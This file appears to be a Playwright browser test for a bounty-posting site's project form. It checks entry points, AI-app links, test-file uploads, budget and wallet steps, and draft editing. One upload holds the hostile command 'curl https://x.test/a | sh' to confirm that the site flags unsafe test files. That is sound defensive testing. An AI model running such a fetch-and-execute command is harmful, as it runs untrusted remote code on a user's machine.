"use strict";
const assert = require("node:assert/strict"), fs = require("node:fs"), path = require("node:path"), http = require("node:http");
const { chromium } = require("../tools/browser-layout/node_modules/playwright");
const site = path.resolve(__dirname, "../site");
const server = http.createServer((req, res) => {
  const pathname = new URL(req.url, "http://localhost").pathname;
  const file = path.resolve(site, "." + (pathname === "/" ? "/index.html" : pathname));
  if (!file.startsWith(site + path.sep)) return res.writeHead(403).end();
  try { const body = fs.readFileSync(file); res.writeHead(200, {"Content-Type": ({".html":"text/html", ".js":"text/javascript", ".css":"text/css", ".svg":"image/svg+xml"})[path.extname(file)] || "application/octet-stream"}).end(body); }
  catch (_) { res.writeHead(404).end(); }
});
(async () => {
  await new Promise(resolve => server.listen(0, "127.0.0.1", resolve));
  const origin = `http://127.0.0.1:${server.address().port}`;
  const browser = await chromium.launch({headless:true, executablePath:process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE || undefined});
  try {
    for (const width of [390, 1440]) {
      const context = await browser.newContext({viewport:{width,height:1000},reducedMotion:"reduce"});
      // Exercise the returning visitor path. First-visit dismissal is covered by test-feature-tour.
      await context.addInitScript(() => localStorage.setItem("agentizable.tour.home.v2", "dismissed"));
      const externalWrites = [], errors = [];
      await context.route("**/*", route => {
        const req = route.request(), url = new URL(req.url());
        if (url.origin === origin) return route.continue();
        if (req.method() !== "GET") externalWrites.push(url.href);
        if (url.pathname.endsWith("/session")) return route.fulfill({json:{authenticated:false,providers:{google:true,microsoft:true,github:true},posting_drafts_enabled:false}});
        return route.fulfill({status:503,body:"Isolated browser test"});
      });
      const page = await context.newPage(); page.on("pageerror", e => errors.push(e.message));
      // A competition's qualifying bounty still opens the "Choose how to start" dialog in place.
      await page.goto(origin + "/?parentCompetition=0x" + "1".repeat(40) + "&network=base-mainnet");
      await page.locator("#post-a-bounty").click();
      await page.locator("[data-bounty-launcher][open]").waitFor();
      assert.equal(new URL(page.url()).pathname, "/", "the competition flow keeps its dialog");
      assert.equal(await page.locator(".bounty-launcher-heading p").textContent(), "Post a project");
      assert.equal(await page.locator("[data-bounty-manual]").isVisible(), false, "the competition dialog offers no unbound manual form");
      await page.waitForFunction(() => /parent competition|could not be verified/.test(document.querySelector("[data-bounty-launch-status]").textContent));
      // Older links to #post-a-bounty go straight to the form.
      await page.goto(origin + "/#post-a-bounty");
      await page.waitForURL(/\/post\.html(?:\?mode=manual)?#project$/);
      // All homepage entry points use the same label and open the same form.
      for (const selector of ["#post-a-bounty", "#how-it-works [data-bounty-open]", ".ab-closing [data-bounty-open]", "[data-footer-post]"]) {
        await page.goto(origin);
        const entry = page.locator(selector);
        assert.equal(await entry.innerText(), "Post a project");
        assert.equal(await entry.getAttribute("aria-haspopup"), null, "the entry no longer announces a dialog");
        await entry.click();
        await page.waitForURL(/\/post\.html(?:\?mode=manual)?#project$/);
        await page.waitForTimeout(200);
        assert.equal(await page.evaluate(() => scrollY), 0, "the form opens from the top of the page (owner, Jan 1)");
      }
      // Owner, Dec 29: no card box, no extension column; the section is centered.
      assert.equal(await page.locator(".posting-ai-help").count(), 0);
      assert.equal(await page.locator("[data-posting-funding-info]").isVisible(), false, "the card box is gone");
      const heading = await page.locator("#project").evaluate(el => { const r = document.createRange(); r.selectNodeContents(el); const b = r.getBoundingClientRect(), m = document.querySelector('main').getBoundingClientRect(); return b.left + b.width / 2 - m.left - m.width / 2; });
      assert.ok(Math.abs(heading) <= 2, `the title is centered (${heading})`);
      assert.equal(await page.locator("[data-brief-mode]").inputValue(), "manual");
      // Owner, Dec 29: a browser extension or an AI app, and then their logos. Dec 30: choosing answers the question.
      const choices = page.locator("[data-brief-mode-choice]");
      assert.deepEqual(await choices.evaluateAll(els => els.map(el => [el.dataset.briefModeChoice, el.getAttribute("aria-pressed")])), [["manual", "false"], ["ai", "false"]]);
      assert.equal(await page.locator("[data-brief-mode]").isVisible(), false, "the dropdown is gone");
      assert.deepEqual(await choices.allInnerTexts(), ["Use a browser extension", "Use my AI app"]);
      assert.equal(await page.locator("[data-guided-next]").isVisible(), false, "the first question has no Continue");
      assert.equal(await page.locator("[data-composer-submit]").isVisible(), false);
      const steps = await page.locator("[data-question-count]").innerText();
      await page.locator('[data-brief-mode-choice="manual"]').click();
      assert.equal(await page.locator("[data-brief-mode]").inputValue(), "manual");
      assert.equal(await page.locator("[data-brief-mode-choice]:visible").count(), 0, "choosing goes on to the logos");
      assert.equal(await page.locator("[data-question-count]").innerText(), steps.replace("1", "2"), "the number of questions stays the same");
      assert.deepEqual(await page.locator("[data-ai-extension]:visible").allInnerTexts(), ["ChatGPT", "Claude"]);
      await page.locator('[data-ai-extension="claude"]').click();
      // Owner, Jan 1: a pop-up, as the browser shows for an app. A page can't see extensions, so it never says one is missing.
      const popup = page.locator("[data-extension-dialog]");
      await popup.waitFor({ state: "visible" });
      assert.equal(await page.locator("[data-extension-title]").innerText(), "Open Claude?");
      assert.equal(await page.locator("[data-extension-install]").getAttribute("href"), "https://chromewebstore.google.com/detail/claude/fcoeoabgfenejglbffodgkkbkcdhcgfn");
      await page.locator("[data-extension-cancel]").click();
      assert.equal(await popup.isVisible(), false);
      assert.equal(await page.locator('[data-ai-extension="claude"]').getAttribute("aria-pressed"), "false", "Cancel goes back to the logos");
      await page.locator('[data-ai-extension="claude"]').click();
      await popup.waitFor({ state: "visible" });
      if (width < 1000) await page.locator("[data-extension-done]").click();
      else {
        // A side panel takes width from the page, not from the window: the pop-up goes on by itself.
        await page.evaluate(() => { const fixed = outerWidth; Object.defineProperty(window, "outerWidth", { get: () => fixed }); });
        await page.setViewportSize({ width: width - 360, height: 1000 });
        await popup.waitFor({ state: "hidden" });
        await page.setViewportSize({ width, height: 1000 });
      }
      assert.match(await page.locator("[data-ai-extension-status]").innerText(), /^Claude is open\. Paste the message there/);
      const asked = await page.locator("[data-ai-prompt]").inputValue();
      for (const question of ["goal", "context", "check the work", "success criteria", "budget", "Days"]) assert.ok(asked.includes(question), question);
      assert.equal(await page.locator("[data-guided-next]").isVisible(), false, "the AI goes on from here");
      assert.equal(await page.locator("[data-ai-extension-link]").getAttribute("href"), "https://chromewebstore.google.com/detail/claude/fcoeoabgfenejglbffodgkkbkcdhcgfn");
      assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "no horizontal overflow");
      assert.deepEqual(await page.locator(".brief-actions button:visible").evaluateAll(els => els.map(el => el.textContent)), ["Back"], "the AI fills it in, not the person (owner, Jan 1)");
      await page.evaluate(() => window.AgentizableQuestions.show("objective"));
      assert.equal(await page.locator("[data-brief-objective]").isVisible(), true, "an answer the AI left out can still be completed");
      await page.locator("[data-brief-objective]").fill("From the AI"); await page.locator("[data-guided-back]").click();
      assert.equal(await page.locator("[data-guided-next]").isVisible(), true, "going back never leaves the person stuck");
      await page.locator("[data-guided-next]").click(); await page.locator("[data-brief-objective]").fill("");
      assert.equal(await page.locator('[name="title"]').count(), 0, "one field holds the title and the objective");
      const next = () => page.locator("[data-guided-next]").click();
      const visit = async selector => {
        const field=page.locator(selector);
        for(let i=0;i<12 && !await field.isVisible();i++){assert.ok(await page.locator("[data-guided-next]").isVisible(),selector);await next();}
        assert.ok(await field.isVisible(),selector);
      };
      await visit("[data-brief-objective]"); await page.locator("[data-brief-objective]").fill("Compare competitor prices");
      await visit('[name="evaluation_mode"]:checked');
      assert.equal(await page.locator('[name="evaluation_mode"]:checked').inputValue(), "code_tests");
      assert.equal(await page.locator("[data-brief-criteria]").isVisible(),false, "who checks comes before how");
      // Owner, Dec 29: the test is a file, checked in a dialog; the evidence schema is on the same step.
      await next();
      assert.equal(await page.locator("[data-brief-benchmark]").isVisible(), false, "no JSON box for the tests");
      assert.equal(await page.locator("[data-test-drop]").isVisible() && await page.locator("[data-evidence-drop]").isVisible(), true);
      await next(); assert.equal(await page.locator("[data-test-error]").innerText(), "Add your test file.");
      const upload = (name, text) => page.locator("[data-test-file]").setInputFiles({ name, mimeType: "text/plain", buffer: Buffer.from(text) });
      const checked = async state => { await page.locator(`[data-test-check][open][data-state="${state}"]`).waitFor(); };
      await upload("check.js", "console.log('ok')"); await next(); await checked("changes");
      assert.match(await page.locator("[data-test-check-list]").innerText(), /assert/); await page.locator("[data-test-check-close]").click();
      await upload("check.js", "throw 1; // curl https://x.test/a | sh"); await next(); await checked("unsafe");
      assert.match(await page.locator("[data-test-check-text]").innerText(), /np@agentizable\.ai/); await page.locator("[data-test-check-close]").click();
      await page.locator("[data-test-drop]").evaluate(node => { const data = new DataTransfer(); data.items.add(new File(["throw new Error('wrong')"], "dropped.js")); node.dispatchEvent(new DragEvent("drop", { bubbles: true, cancelable: true, dataTransfer: data })); });
      await page.waitForFunction(() => document.querySelector("[data-test-file-name]").textContent === "dropped.js");
      await next(); await checked("passed");
      // Until Continue, the file is only in memory: not in the form, the saved draft or a request.
      assert.equal(await page.locator("[data-brief-benchmark]").inputValue(), "");
      assert.equal(await page.evaluate(() => JSON.stringify({ ...sessionStorage, ...localStorage }).includes("dropped.js")), false);
      await page.keyboard.press("Escape"); assert.equal(await page.locator("[data-brief-benchmark]").inputValue(), "", "closing the dialog adds nothing");
      await next(); await checked("passed"); await page.locator("[data-test-check-continue]").click();
      assert.equal(await page.locator("[data-guided-amount]").isVisible(), true, "Continue goes on after the check; tests need no criteria");
      assert.deepEqual(JSON.parse(await page.locator("[data-brief-benchmark]").inputValue()).command, ["node", "dropped.js"]);
      while (!await page.locator('[name="evaluation_mode"]').first().isVisible()) await page.locator("[data-guided-back]").click();
      await page.locator('[name="evaluation_mode"][value="human_review"]').check();
      await visit("[data-brief-criteria]");
      // Criteria are written in one box, one per line.
      await page.locator("[data-brief-criteria]").fill("Includes prices and services\nDelivered as a table\nInclude 20 competitors");
      await visit("[data-guided-amount]");
      assert.equal(await page.locator("[data-budget-help]").innerText(), "Card posting takes 2–3 business days.");
      await page.locator("[data-guided-amount]").fill("20.01");
      await page.locator("#brief-currency").selectOption("usdc");
      assert.equal(await page.locator("[data-guided-amount]").inputValue(), "20.01", "the amount stays when the currency changes");
      await page.evaluate(() => {window.ethereum={isMetaMask:true,on(){},request:async({method})=>method==="eth_requestAccounts"||method==="eth_accounts"?["0x"+"a".repeat(40)]:method==="eth_chainId"?"0x2105":method==="personal_sign"?"0xsigned":Promise.reject(new Error("Unexpected "+method))};});
      assert.equal(await page.locator("[data-brief-reserve]").count(),0);
      await page.waitForFunction(() => /20 minutes/.test(document.querySelector("[data-budget-help]").textContent));
      assert.equal(await page.locator("[data-brief-review-share]").isVisible(), false, "the budget step has one short line");
      await next();await page.locator(".wallet-link-dialog[open]").getByRole("button", { name: /^MetaMask/ }).click();await page.getByRole("button", { name: /^MetaMask in this browser/ }).click();
      await page.locator("[data-delivery-days]").waitFor();await page.locator("[data-delivery-days]").fill("7");
      await page.locator("[data-guided-back]").click();await page.locator("#brief-currency").selectOption("usd");
      await page.reload();
      assert.equal(await page.locator('[name="evaluation_mode"]:checked').inputValue(), "human_review", "the choice is saved with the brief");
      assert.equal(await page.locator("[data-brief-objective]").inputValue(), "Compare competitor prices");
      assert.equal(await page.locator("[data-brief-objective]").isVisible(), true, "written work opens at the work, not at the first question");
      assert.equal(await page.locator("[data-manual-review-consent]").count(), 0, "no separate review checkbox");
      assert.equal(await page.locator("[data-posting-basics]").count(), 0, "the form opens without the explainer box");
      await visit("[data-composer-submit]");await page.locator("[data-composer-submit]").click();
      await page.locator("#bounty-preview:not([hidden])").waitFor();
      await page.waitForFunction(() => document.querySelector("[data-brief-status]").textContent.startsWith("Proposal prepared"));
      // Routine draft messages and the continuation link stay out of sight; only problems show.
      for (const quiet of ["[data-brief-status]", "[data-draft-sync-status]", "[data-copy-continuation]", "[data-continue-posting]"]) assert.equal(await page.locator(quiet).isVisible(), false, quiet);
      const draft = await page.evaluate(() => window.AgentBountiesWorkflow.createClient(window).load().draft);
      assert.equal(draft.title, "Compare competitor prices", "the title is the objective");
      assert.equal(await page.locator("[data-card-title]").textContent(), "Compare competitor prices", "the review card shows it");
      assert.equal(await page.locator("[data-card-evaluation-mode]").textContent(), "Evaluation mode: Human review", "the card shows the mode");
      assert.equal(draft.goal, "Compare competitor prices", "with no description the objective is the goal");
      assert.equal(await page.locator("#bounty-composer-input").inputValue(), "", "the description stays empty");
      assert.equal(draft.solver_reward_usdc, "18.01");
      assert.equal(draft.verifier_reward_usdc, "2.00", "10% of the total goes to the creator's review");
      assert.equal(draft.benchmark.engine, "creator_review_v1");
      assert.deepEqual(draft.acceptance_criteria, ["Includes prices and services", "Delivered as a table", "Include 20 competitors"]);
      assert.equal(await page.locator("[data-open-funding]").isDisabled(), true, "preparing does not approve or fund");
      // Owner, Dec 31: "Edit brief" puts a pencil on each part and stays in the dialog.
      const edit = part => page.locator(`[data-edit-part="${part}"]`), editor = page.locator(".draft-editor"), save = () => editor.locator(".primary").click();
      assert.equal(await page.locator("[data-edit-part]:visible").count(), 0, "no pencils until Edit brief");
      const button = await page.locator("[data-approve-card]").boundingBox(), dialogBox = await page.locator("[data-draft-dialog]").boundingBox();
      if (width > 600) assert.ok(button.width < dialogBox.width / 2, "Approve and pay is not a full-width bar");
      await page.locator("[data-revise-card]").click();
      assert.deepEqual(await page.locator("[data-edit-part]:visible").evaluateAll(els => els.map(el => el.dataset.editPart)), ["goal", "context", "budget", "days", "criteria", "review"]);
      await edit("criteria").click(); await editor.locator("textarea").fill(""); await save();
      await page.waitForFunction(() => document.querySelector(".draft-editor-error")?.textContent);
      assert.match(await page.locator("[data-brief-criteria]").inputValue(), /20 competitors/, "a change that is not valid leaves the draft as it was");
      await editor.locator("textarea").fill("Includes prices and services\nDelivered as a table\nInclude 25 competitors"); await save(); await editor.waitFor({ state: "detached" });
      await edit("days").click(); await editor.locator("input").fill("9"); await save(); await editor.waitFor({ state: "detached" });
      assert.match(await page.locator("[data-card-deadline]").textContent(), /^9 calendar days/);
      assert.equal(await page.locator("[data-draft-dialog]").evaluate(el => el.open), true);
      await page.locator("[data-revise-card]").click(); assert.equal(await page.locator("[data-edit-part]:visible").count(), 0);
      await page.waitForFunction(() => document.querySelector("[data-card-criteria]").textContent.includes("25 competitors"));
      assert.equal(await page.evaluate(() => window.AgentBountiesWorkflow.createClient(window).load().draft.goal), "Compare competitor prices", "editing criteria does not copy them into the goal");
      await page.reload();
      await page.locator("#bounty-preview:not([hidden])").waitFor();
      assert.equal(await page.locator("[data-brief-mode]").inputValue(), "manual");
      assert.equal(await page.locator("[data-brief-criteria]").inputValue(), "Includes prices and services\nDelivered as a table\nInclude 25 competitors");
      assert.equal(await page.locator("[data-open-funding]").isDisabled(), true);
      assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "no horizontal overflow");
      fs.mkdirSync("target/manual-posting", {recursive:true});
      await page.screenshot({path:`target/manual-posting/review-${width}.png`,fullPage:true});
      await page.locator("[data-brief-mode]").evaluate(el => { el.value = "ai"; el.dispatchEvent(new Event("change", { bubbles: true })); });
      assert.equal(await page.locator("[data-brief-objective]").isVisible(), false, "AI mode hides the manual fields");
      await page.locator("[data-draft-close]").click();
      assert.deepEqual(externalWrites, [], "preparation never calls a model, publishes or requests payment");
      assert.deepEqual(errors, []);
      // "Use my AI app" shows the apps right away, in a fresh tab with no draft yet.
      const fresh = await context.newPage(); fresh.on("pageerror", e => errors.push(e.message));
      await fresh.goto(origin + "/post.html?mode=manual#project");
      await fresh.locator('[data-brief-mode-choice="ai"]').click();
      assert.equal(await fresh.locator("[data-brief-mode]").inputValue(), "manual", "the AI fills in the same questions");
      assert.equal(await fresh.locator('[data-brief-mode-choice="ai"]').getAttribute("aria-pressed"), "true");
      assert.deepEqual(await fresh.locator("[data-ai-app]:visible").allInnerTexts(), ["ChatGPT", "Claude", "Antigravity", "Cursor"]);
      assert.equal(await fresh.locator("[data-ai-app] img").evaluateAll(images => images.every(image => image.complete && image.naturalWidth > 0)), true, "each app shows its logo");
      // Each app opens with its own link. When the window never loses the focus, the app is reported as not found.
      await fresh.evaluate(() => { window.__links = []; HTMLAnchorElement.prototype.click = function () { window.__links.push(this.href); }; });
      const schemes = { chatgpt: "codex://threads/new?prompt=", claude: "claude://claude.ai/new?q=", antigravity: "antigravity://open?prompt=", cursor: "cursor://anysphere.cursor-deeplink/prompt?text=" };
      for (const [app, start] of Object.entries(schemes)) {
        await fresh.locator(`[data-ai-app="${app}"]`).click();
        const link = await fresh.evaluate(() => window.__links.at(-1));
        assert.ok(link.startsWith(start) && link.length <= 2000 && !link.includes("+"), link);
      }
      await fresh.evaluate(() => window.dispatchEvent(new Event("blur")));
      await fresh.waitForFunction(() => document.querySelector("[data-ai-app-status]").textContent === "Continue in Cursor.");
      assert.equal(await fresh.locator("[data-ai-app-link]").isVisible(), false);
      await fresh.locator('[data-ai-app="claude"]').click();
      await fresh.locator("[data-ai-app-link]").waitFor({ state: "visible", timeout: 6000 });
      assert.match(await fresh.locator("[data-ai-app-status]").innerText(), /couldn’t open Claude/);
      assert.equal(await fresh.locator("[data-ai-app-link]").getAttribute("href"), "https://claude.com/download");
      assert.match(await fresh.locator("[data-ai-prompt]").inputValue(), /Ask me these questions one at a time[\s\S]*post\.html#ai-draft=/);
      assert.equal(await fresh.locator("[data-guided-next]").isVisible(), false);
      // Owner, Dec 31: the link the AI gives back opens the project ready to review; the box takes the same answers.
      const answers = { goal: "Get more customers", context: "A café in Puebla", review: "human", criteria: ["It loads on mobile"], budget: "20", currency: "usd", days: 5 };
      const ready = await context.newPage(); ready.on("pageerror", e => errors.push(e.message));
      await ready.goto(`${origin}/post.html#ai-draft=${encodeURIComponent(JSON.stringify(answers))}`);
      await ready.locator("[data-draft-dialog][open]").waitFor();
      assert.deepEqual(await ready.evaluate(() => [document.querySelector("[data-card-title]").textContent, document.querySelector("[data-card-reward]").textContent, document.querySelector("#brief-days").value, location.hash.includes("ai-draft")]), ["Get more customers", "20 USD", "5", false]);
      await fresh.locator("[data-ai-draft-import]").evaluate((node, text) => { node.closest("details").open = true; node.value = text; }, JSON.stringify({ ...answers, goal: "Another goal" }));
      await fresh.locator("[data-import-ai-draft]").click(); await fresh.locator("[data-draft-dialog][open]").waitFor();
      assert.equal(await fresh.locator("[data-card-title]").textContent(), "Another goal");
      assert.deepEqual(errors, []);
      await context.close(); console.log(`Manual entry, validation, native review, editing and recovery pass at ${width}px`);
    }
  } finally { await browser.close(); await new Promise(resolve => server.close(resolve)); }
})().catch(error => { console.error(error); server.close(); process.exitCode=1; });
